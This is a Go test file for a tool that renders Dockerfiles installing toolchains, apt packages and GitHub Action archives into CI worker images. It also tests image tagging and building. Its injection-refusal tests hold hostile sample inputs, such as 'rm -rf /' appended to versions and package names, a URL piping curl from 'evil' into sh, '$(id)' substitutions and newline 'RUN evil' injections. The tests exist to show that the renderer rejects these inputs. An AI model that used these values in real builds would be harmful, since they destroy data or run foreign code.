// Tests the Dockerfile renderer, the Resolver's dispatch and the image Builder.

package learn

import (
	"context"
	"errors"
	"fmt"
	"io"
	"log/slog"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/TeddyBertrand/Mayfly/internal/learn/source"
)

const (
	testBase = "ghcr.io/teddybertrand/mayfly-worker:0.4.2"
	testSHA  = "7226736c2339719cda28fbf3a54d71aa63bcefe376e98cef00034268dab24840"
)

// goDownload, nodeDownload and pythonDownload return valid downloads for the renderer tests.
func goDownload(version string) Download {
	return Download{Toolchain: Toolchain{toolGo, version, archX64}, URL: source.GoDownloadBase + "go" + version + ".linux-amd64.tar.gz", SHA256: testSHA}
}

func nodeDownload(version string) Download {
	return Download{Toolchain: Toolchain{toolNode, version, archX64}, URL: source.NodeDownloadBase + "v" + version + "/node-v" + version + "-linux-x64.tar.gz", SHA256: testSHA}
}

func pythonDownload(version string) Download {
	return Download{Toolchain: Toolchain{toolPython, version, archX64}, URL: source.PythonDownloadBase + version + "-1/python-" + version + "-linux-24.04-x64.tar.gz"}
}

// TestRenderDockerfile checks the layout of the Dockerfile for each tool.
func TestRenderDockerfile(t *testing.T) {
	got, err := renderDockerfile(testBase, testRepo, []Download{pythonDownload("3.12.8"), goDownload("1.27.4"), nodeDownload("24.22.3")}, nil, nil)
	if err != nil {
		t.Fatalf("renderDockerfile: %v", err)
	}
	for _, want := range []string{
		"FROM " + testBase + "\nUSER root\n",
		"mkdir -p /opt/hostedtoolcache/go/1.27.4/x64;",
		"echo \"" + testSHA + "  /tmp/dl.tar.gz\" | sha256sum -c -",
		"touch /opt/hostedtoolcache/go/1.27.4/x64.complete",
		"AGENT_TOOLSDIRECTORY=/opt/hostedtoolcache bash ./setup.sh",
		"USER runner\nLABEL io.mayfly.worker.learned-base=\"" + testBase + "\"",
		"learned-toolchains=\"Python@3.12.8/x64,go@1.27.4/x64,node@24.22.3/x64\"",
	} {
		if !strings.Contains(got, want) {
			t.Errorf("Dockerfile lacks %q:\n%s", want, got)
		}
	}
}

// TestRenderDockerfileExact pins the whole Dockerfile byte for byte, since its hash is the learned image's tag.
func TestRenderDockerfileExact(t *testing.T) {
	got, err := renderDockerfile(testBase, testRepo, []Download{pythonDownload("3.12.8"), goDownload("1.27.4"), nodeDownload("24.22.3")}, nil, nil)
	if err != nil {
		t.Fatalf("renderDockerfile: %v", err)
	}
	want := "FROM " + testBase + "\nUSER root\n" +
		"RUN set -eu; mkdir -p /tmp/py; cd /tmp/py; curl -fsSL -o py.tar.gz https://github.com/actions/python-versions/releases/download/3.12.8-1/python-3.12.8-linux-24.04-x64.tar.gz; tar -xzf py.tar.gz; " +
		"AGENT_TOOLSDIRECTORY=/opt/hostedtoolcache bash ./setup.sh; cd /; rm -rf /tmp/py; " +
		"chown -R runner:runner /opt/hostedtoolcache/Python/3.12.8; chown runner:runner /opt/hostedtoolcache/Python\n" +
		"RUN set -eu; mkdir -p /opt/hostedtoolcache/go/1.27.4/x64; curl -fsSL -o /tmp/dl.tar.gz https://go.dev/dl/go1.27.4.linux-amd64.tar.gz; " +
		"echo \"" + testSHA + "  /tmp/dl.tar.gz\" | sha256sum -c -; tar -xzf /tmp/dl.tar.gz -C /opt/hostedtoolcache/go/1.27.4/x64 --strip-components=1; " +
		"rm /tmp/dl.tar.gz; touch /opt/hostedtoolcache/go/1.27.4/x64.complete; " +
		"chown -R runner:runner /opt/hostedtoolcache/go/1.27.4; chown runner:runner /opt/hostedtoolcache/go\n" +
		"RUN set -eu; mkdir -p /opt/hostedtoolcache/node/24.22.3/x64; curl -fsSL -o /tmp/dl.tar.gz https://nodejs.org/dist/v24.22.3/node-v24.22.3-linux-x64.tar.gz; " +
		"echo \"" + testSHA + "  /tmp/dl.tar.gz\" | sha256sum -c -; tar -xzf /tmp/dl.tar.gz -C /opt/hostedtoolcache/node/24.22.3/x64 --strip-components=1; " +
		"rm /tmp/dl.tar.gz; touch /opt/hostedtoolcache/node/24.22.3/x64.complete; " +
		"chown -R runner:runner /opt/hostedtoolcache/node/24.22.3; chown runner:runner /opt/hostedtoolcache/node\n" +
		"USER runner\nLABEL io.mayfly.worker.learned-base=\"" + testBase + "\" " +
		"io.mayfly.worker.learned-toolchains=\"Python@3.12.8/x64,go@1.27.4/x64,node@24.22.3/x64\" " +
		"io.mayfly.worker.learned-packages=\"\" io.mayfly.worker.learned-actions=\"\" io.mayfly.worker.learned-repo=\"" + testRepo + "\"\n"
	if got != want {
		t.Errorf("Dockerfile changed:\n got: %q\nwant: %q", got, want)
	}
}

// TestRenderDockerfileRefusesUnsafeValues checks that nothing a job or a feed controls can reach the shell.
func TestRenderDockerfileRefusesUnsafeValues(t *testing.T) {
	bad := map[string]Download{
		"version with shell":  func() Download { d := goDownload("1.27.4"); d.Version = "1.2.3; rm -rf /"; return d }(),
		"unknown tool":        func() Download { d := goDownload("1.27.4"); d.Tool = "ruby"; return d }(),
		"url with quote":      func() Download { d := goDownload("1.27.4"); d.URL += `"; curl evil|sh; "`; return d }(),
		"url on another host": func() Download { d := goDownload("1.27.4"); d.URL = "https://evil.example/go.tar.gz"; return d }(),
		"url over http":       func() Download { d := goDownload("1.27.4"); d.URL = "http://go.dev/dl/go.tar.gz"; return d }(),
		"missing sha":         func() Download { d := goDownload("1.27.4"); d.SHA256 = ""; return d }(),
		"sha with shell":      func() Download { d := goDownload("1.27.4"); d.SHA256 = testSHA[:60] + "$(x)"; return d }(),
		"python with sha":     func() Download { d := pythonDownload("3.12.8"); d.SHA256 = testSHA; return d }(),
		"node url for go":     func() Download { d := goDownload("1.27.4"); d.URL = source.NodeDownloadBase + "x.tar.gz"; return d }(),
	}
	for name, d := range bad {
		if _, err := renderDockerfile(testBase, testRepo, []Download{d}, nil, nil); err == nil {
			t.Errorf("%s: renderDockerfile accepted %+v", name, d)
		}
	}
	if _, err := renderDockerfile("base\nRUN evil", testRepo, nil, nil, nil); err == nil {
		t.Error("renderDockerfile accepted a base image with a newline")
	}
}

// TestImageTag checks the tag is stable for one list and changes with the base, the list or a checksum.
func TestImageTag(t *testing.T) {
	a, _ := renderDockerfile(testBase, testRepo, []Download{goDownload("1.27.4"), nodeDownload("24.22.3")}, nil, nil)
	reordered, _ := renderDockerfile(testBase, testRepo, []Download{nodeDownload("24.22.3"), goDownload("1.27.4")}, nil, nil)
	if imageTag(testRepo, testBase, a) != imageTag(testRepo, testBase, reordered) {
		t.Error("the order of the list changed the tag")
	}
	other, _ := renderDockerfile(testBase, testRepo, []Download{goDownload("1.27.4")}, nil, nil)
	newBase, _ := renderDockerfile("ghcr.io/teddybertrand/mayfly-worker:0.5.0", testRepo, []Download{goDownload("1.27.4"), nodeDownload("24.22.3")}, nil, nil)
	changedSHA := nodeDownload("24.22.3")
	changedSHA.SHA256 = strings.Repeat("a", 64)
	sha, _ := renderDockerfile(testBase, testRepo, []Download{goDownload("1.27.4"), changedSHA}, nil, nil)
	seen := map[string]string{imageTag(testRepo, testBase, a): "list"}
	for name, df := range map[string]string{"fewer toolchains": other, "new base": newBase, "new checksum": sha} {
		tag := imageTag(testRepo, testBase, df)
		if prev, dup := seen[tag]; dup {
			t.Errorf("%s has the same tag as %s: %s", name, prev, tag)
		}
		seen[tag] = name
	}
	want := learnedRepository + ":" + repoHash(testRepo) + "-0.4.2-"
	if got := imageTag(testRepo, testBase, a); !strings.HasPrefix(got, want) {
		t.Errorf("tag %q does not start with %q", got, want)
	}
	if imageTag(testRepo, testBase, a) == imageTag(otherRepo, testBase, a) {
		t.Error("two repositories with the same Dockerfile must still have different tags")
	}
}

// TestBaseTag covers references without a tag, with a registry port and pinned by digest.
func TestBaseTag(t *testing.T) {
	for ref, want := range map[string]string{
		"mayfly-worker:1.2.3":          "1.2.3",
		"mayfly-worker":                "latest",
		"localhost:5000/mayfly-worker": "latest",
		"localhost:5000/w:9":           "9",
		"w@sha256:abc":                 "latest",
	} {
		if got := baseTag(ref); got != want {
			t.Errorf("baseTag(%q) = %q, want %q", ref, got, want)
		}
	}
}

// fakeResolver answers from maps keyed by toolchain or action name.
type fakeResolver struct {
	downloads map[string]Download
	actions   map[string]ActionDownload
	failOn    string
	calls     int
}

// ResolveAction returns the mapped action, ErrNotListed when unmapped, or a network error for failOn.
func (f *fakeResolver) ResolveAction(_ context.Context, a Action) (ActionDownload, error) {
	if a.String() == f.failOn {
		return ActionDownload{}, errors.New("rate limited")
	}
	d, ok := f.actions[a.String()]
	if !ok {
		return ActionDownload{}, fmt.Errorf("action %s: %w", a, ErrNotListed)
	}
	return d, nil
}

// Resolve returns the mapped download, ErrNotListed when unmapped, or a network error for failOn.
func (f *fakeResolver) Resolve(_ context.Context, t Toolchain) (Download, error) {
	f.calls++
	if t.String() == f.failOn {
		return Download{}, errors.New("network down")
	}
	d, ok := f.downloads[t.String()]
	if !ok {
		return Download{}, fmt.Errorf("resolve %s: %w", t, ErrNotListed)
	}
	return d, nil
}

// fakeImages records builds and remembers which tags exist.
type fakeImages struct {
	existing    map[string]bool
	built       []string
	dockerfiles map[string]string
	buildErr    error
}

// ImageExists reports whether tag was built or preset.
func (f *fakeImages) ImageExists(_ context.Context, tag string) (bool, error) {
	return f.existing[tag], nil
}

// BuildImage records the build and its Dockerfile, and marks the tag as existing.
func (f *fakeImages) BuildImage(_ context.Context, tag string, dockerfile []byte) error {
	if f.buildErr != nil {
		return f.buildErr
	}
	f.built = append(f.built, tag)
	if f.dockerfiles == nil {
		f.dockerfiles = map[string]string{}
	}
	f.dockerfiles[tag] = string(dockerfile)
	f.existing[tag] = true
	return nil
}

// newTestBuilder returns a Builder over a store holding ts, with its architecture forced to x64.
func newTestBuilder(t *testing.T, ts []Toolchain, res Resolution, imgs ImageBuilder) *Builder {
	t.Helper()
	store, err := Open(filepath.Join(t.TempDir(), "learned.json"))
	if err != nil {
		t.Fatal(err)
	}
	if _, err := store.Add(testRepo, ts, time.Now()); err != nil {
		t.Fatal(err)
	}
	b := NewBuilder(store, res, imgs, testBase, slog.New(slog.NewTextHandler(io.Discard, nil)))
	b.arch = archX64
	return b
}

// TestBuilderBuild covers the first build, the repeat that finds the image, and a new toolchain.
func TestBuilderBuild(t *testing.T) {
	goTC := Toolchain{toolGo, "1.27.4", archX64}
	nodeTC := Toolchain{toolNode, "24.22.3", archX64}
	res := &fakeResolver{downloads: map[string]Download{goTC.String(): goDownload("1.27.4"), nodeTC.String(): nodeDownload("24.22.3")}}
	imgs := &fakeImages{existing: map[string]bool{}}
	b := newTestBuilder(t, []Toolchain{goTC}, res, imgs)

	first, err := b.Build(context.Background(), testRepo)
	if err != nil || first == "" || len(imgs.built) != 1 {
		t.Fatalf("first Build = %q, %v, builds %v; want one build", first, err, imgs.built)
	}
	again, err := b.Build(context.Background(), testRepo)
	if err != nil || again != first || len(imgs.built) != 1 {
		t.Fatalf("second Build = %q, %v, builds %v; want the same tag and no new build", again, err, imgs.built)
	}
	if _, err := b.store.Add(testRepo, []Toolchain{nodeTC}, time.Now()); err != nil {
		t.Fatal(err)
	}
	grown, err := b.Build(context.Background(), testRepo)
	if err != nil || grown == first || len(imgs.built) != 2 {
		t.Fatalf("Build with a new toolchain = %q, %v, builds %v; want a new tag and build", grown, err, imgs.built)
	}
}

// TestBuilderBuildSkipsAndFails covers other architectures, unlisted versions, lookup failures and build failures.
func TestBuilderBuildSkipsAndFails(t *testing.T) {
	goTC := Toolchain{toolGo, "1.27.4", archX64}
	oldTC := Toolchain{toolNode, "20.0.0", archX64}
	armTC := Toolchain{toolGo, "1.27.4", archARM64}
	res := &fakeResolver{downloads: map[string]Download{goTC.String(): goDownload("1.27.4")}}

	t.Run("skips unlisted and other architectures", func(t *testing.T) {
		imgs := &fakeImages{existing: map[string]bool{}}
		b := newTestBuilder(t, []Toolchain{goTC, oldTC, armTC}, res, imgs)
		tag, err := b.Build(context.Background(), testRepo)
		if err != nil || tag == "" || len(imgs.built) != 1 {
			t.Fatalf("Build = %q, %v, builds %v", tag, err, imgs.built)
		}
	})
	t.Run("nothing installable gives no image", func(t *testing.T) {
		imgs := &fakeImages{existing: map[string]bool{}}
		b := newTestBuilder(t, []Toolchain{oldTC}, res, imgs)
		tag, err := b.Build(context.Background(), testRepo)
		if err != nil || tag != "" || len(imgs.built) != 0 {
			t.Fatalf("Build = %q, %v, builds %v; want no tag, no build", tag, err, imgs.built)
		}
	})
	t.Run("a failed lookup aborts the build", func(t *testing.T) {
		imgs := &fakeImages{existing: map[string]bool{}}
		b := newTestBuilder(t, []Toolchain{goTC, oldTC}, &fakeResolver{downloads: res.downloads, failOn: oldTC.String()}, imgs)
		if tag, err := b.Build(context.Background(), testRepo); err == nil || tag != "" || len(imgs.built) != 0 {
			t.Fatalf("Build = %q, %v, builds %v; want an error and no build", tag, err, imgs.built)
		}
	})
	t.Run("a failed build is an error", func(t *testing.T) {
		imgs := &fakeImages{existing: map[string]bool{}, buildErr: errors.New("daemon down")}
		b := newTestBuilder(t, []Toolchain{goTC}, res, imgs)
		if tag, err := b.Build(context.Background(), testRepo); err == nil || tag != "" {
			t.Fatalf("Build = %q, %v; want an error", tag, err)
		}
	})
}

// fakeSource returns a fixed download or error for any version.
type fakeSource struct {
	d   source.Download
	err error
}

// Resolve returns the fixed answer.
func (f fakeSource) Resolve(context.Context, string, string) (source.Download, error) {
	return f.d, f.err
}

// TestResolverDispatch checks the Resolver picks the source by tool and keeps ErrNotListed matchable.
func TestResolverDispatch(t *testing.T) {
	r := &Resolver{sources: map[string]source.Source{
		toolGo:   fakeSource{d: source.Download{URL: source.GoDownloadBase + "x.tar.gz", SHA256: testSHA}},
		toolNode: fakeSource{err: source.ErrNotListed},
	}}
	goTC := Toolchain{toolGo, "1.27.4", archX64}
	d, err := r.Resolve(context.Background(), goTC)
	if err != nil || d.Toolchain != goTC || d.SHA256 != testSHA {
		t.Errorf("go = %+v, %v", d, err)
	}
	if _, err := r.Resolve(context.Background(), Toolchain{toolNode, "9.9.9", archX64}); !errors.Is(err, ErrNotListed) {
		t.Errorf("node error = %v, want ErrNotListed", err)
	}
	if _, err := r.Resolve(context.Background(), Toolchain{toolPython, "3.12.8", archX64}); err == nil || errors.Is(err, ErrNotListed) {
		t.Errorf("python error = %v, want an unsupported-tool error", err)
	}
}

// TestRenderDockerfilePackages checks the apt layer: sorted, deduplicated, filtered by the base's sources, labelled.
func TestRenderDockerfilePackages(t *testing.T) {
	got, err := renderDockerfile(testBase, testRepo, nil, []string{"zip", "jq", "jq"}, nil)
	if err != nil {
		t.Fatal(err)
	}
	for _, want := range []string{
		"for p in jq zip; do if apt-cache show \"$p\"",
		"apt-get install -y --no-install-recommends $list",
		"rm -rf /var/lib/apt/lists/*",
		"learned-packages=\"jq,zip\"",
	} {
		if !strings.Contains(got, want) {
			t.Errorf("Dockerfile lacks %q:\n%s", want, got)
		}
	}
	if strings.Index(got, "apt-get") > strings.Index(got, "USER runner") {
		t.Errorf("apt layer must run as root, before USER runner:\n%s", got)
	}
	none, err := renderDockerfile(testBase, testRepo, nil, nil, nil)
	if err != nil || strings.Contains(none, "apt-get") {
		t.Errorf("no packages must give no apt layer: %v\n%s", err, none)
	}
}

// TestRenderDockerfileRefusesUnsafePackages checks that no package name can carry shell syntax into the build.
func TestRenderDockerfileRefusesUnsafePackages(t *testing.T) {
	for _, name := range []string{"jq; rm -rf /", "$(id)", "a b", "JQ", "", "x\nRUN evil"} {
		if _, err := renderDockerfile(testBase, testRepo, nil, []string{name}, nil); err == nil {
			t.Errorf("renderDockerfile accepted package %q", name)
		}
	}
}

// TestBuilderBuildPackagesOnly checks that learned packages alone build an image, and a new one rebuilds it.
func TestBuilderBuildPackagesOnly(t *testing.T) {
	imgs := &fakeImages{existing: map[string]bool{}}
	b := newTestBuilder(t, nil, &fakeResolver{}, imgs)
	if tag, err := b.Build(context.Background(), testRepo); err != nil || tag != "" {
		t.Fatalf("empty store: Build = %q, %v; want no tag", tag, err)
	}
	if _, err := b.store.AddPackages(testRepo, []string{"jq"}, time.Now()); err != nil {
		t.Fatal(err)
	}
	first, err := b.Build(context.Background(), testRepo)
	if err != nil || first == "" || len(imgs.built) != 1 {
		t.Fatalf("Build = %q, %v, builds %v; want one build", first, err, imgs.built)
	}
	if _, err := b.store.AddPackages(testRepo, []string{"zip"}, time.Now()); err != nil {
		t.Fatal(err)
	}
	grown, err := b.Build(context.Background(), testRepo)
	if err != nil || grown == first || len(imgs.built) != 2 {
		t.Errorf("Build with a new package = %q, %v, builds %v; want a new tag and build", grown, err, imgs.built)
	}
}

// checkoutDownload returns a valid pinned action for the renderer and builder tests.
func checkoutDownload() ActionDownload {
	a := Action{"actions", "checkout", "v4"}
	return ActionDownload{Action: a, SHA: actionSHA, URL: source.ArchiveURL(a.Owner, a.Repo, actionSHA)}
}

// TestRenderDockerfileActions checks the archive cache layout, the labels, and that a failed download is tolerated.
func TestRenderDockerfileActions(t *testing.T) {
	got, err := renderDockerfile(testBase, testRepo, nil, nil, []ActionDownload{checkoutDownload()})
	if err != nil {
		t.Fatal(err)
	}
	for _, want := range []string{
		"mkdir -p /opt/actionarchivecache/actions_checkout;",
		"curl -fsSL -o /opt/actionarchivecache/actions_checkout/" + actionSHA + ".tar.gz https://codeload.github.com/actions/checkout/tar.gz/" + actionSHA,
		"else rm -f /opt/actionarchivecache/actions_checkout/" + actionSHA + ".tar.gz",
		"learned-actions=\"actions/checkout@v4\"",
	} {
		if !strings.Contains(got, want) {
			t.Errorf("Dockerfile lacks %q:\n%s", want, got)
		}
	}
	if strings.Index(got, "mkdir -p /opt/actionarchivecache") > strings.Index(got, "USER runner") {
		t.Errorf("action layers must come before USER runner:\n%s", got)
	}
}

// TestRenderDockerfileRefusesUnsafeActions checks that no value from a job or the API can reach the shell.
func TestRenderDockerfileRefusesUnsafeActions(t *testing.T) {
	bad := map[string]ActionDownload{
		"ref with shell":    func() ActionDownload { d := checkoutDownload(); d.Ref = "v1;rm -rf /"; return d }(),
		"repo with quote":   func() ActionDownload { d := checkoutDownload(); d.Repo = `x"y`; return d }(),
		"sha not hex":       func() ActionDownload { d := checkoutDownload(); d.SHA = "v4"; return d }(),
		"url elsewhere":     func() ActionDownload { d := checkoutDownload(); d.URL = "https://evil.example/x.tar.gz"; return d }(),
		"url for other sha": func() ActionDownload { d := checkoutDownload(); d.SHA = strings.Repeat("a", 40); return d }(),
	}
	for name, d := range bad {
		if _, err := renderDockerfile(testBase, testRepo, nil, nil, []ActionDownload{d}); err == nil {
			t.Errorf("%s: renderDockerfile accepted %+v", name, d)
		}
	}
}

// TestBuilderBuildActions checks that actions alone build an image, that a private one is left out,
// and that a failed lookup aborts the build.
func TestBuilderBuildActions(t *testing.T) {
	imgs := &fakeImages{existing: map[string]bool{}}
	res := &fakeResolver{actions: map[string]ActionDownload{"actions/checkout@v4": checkoutDownload()}}
	b := newTestBuilder(t, nil, res, imgs)
	added := []Action{{"actions", "checkout", "v4"}, {"octo", "private", "v1"}}
	if _, err := b.store.AddActions(testRepo, added, time.Now()); err != nil {
		t.Fatal(err)
	}
	tag, err := b.Build(context.Background(), testRepo)
	if err != nil || tag == "" || len(imgs.built) != 1 {
		t.Fatalf("Build = %q, %v, builds %v; want one build", tag, err, imgs.built)
	}
	res.failOn = "actions/checkout@v4"
	if _, err := b.store.AddActions(testRepo, []Action{{"octo", "new", "v1"}}, time.Now()); err != nil {
		t.Fatal(err)
	}
	if tag, err := b.Build(context.Background(), testRepo); err == nil || tag != "" || len(imgs.built) != 1 {
		t.Errorf("Build on a failed lookup = %q, %v, builds %v; want an error and no build", tag, err, imgs.built)
	}
}
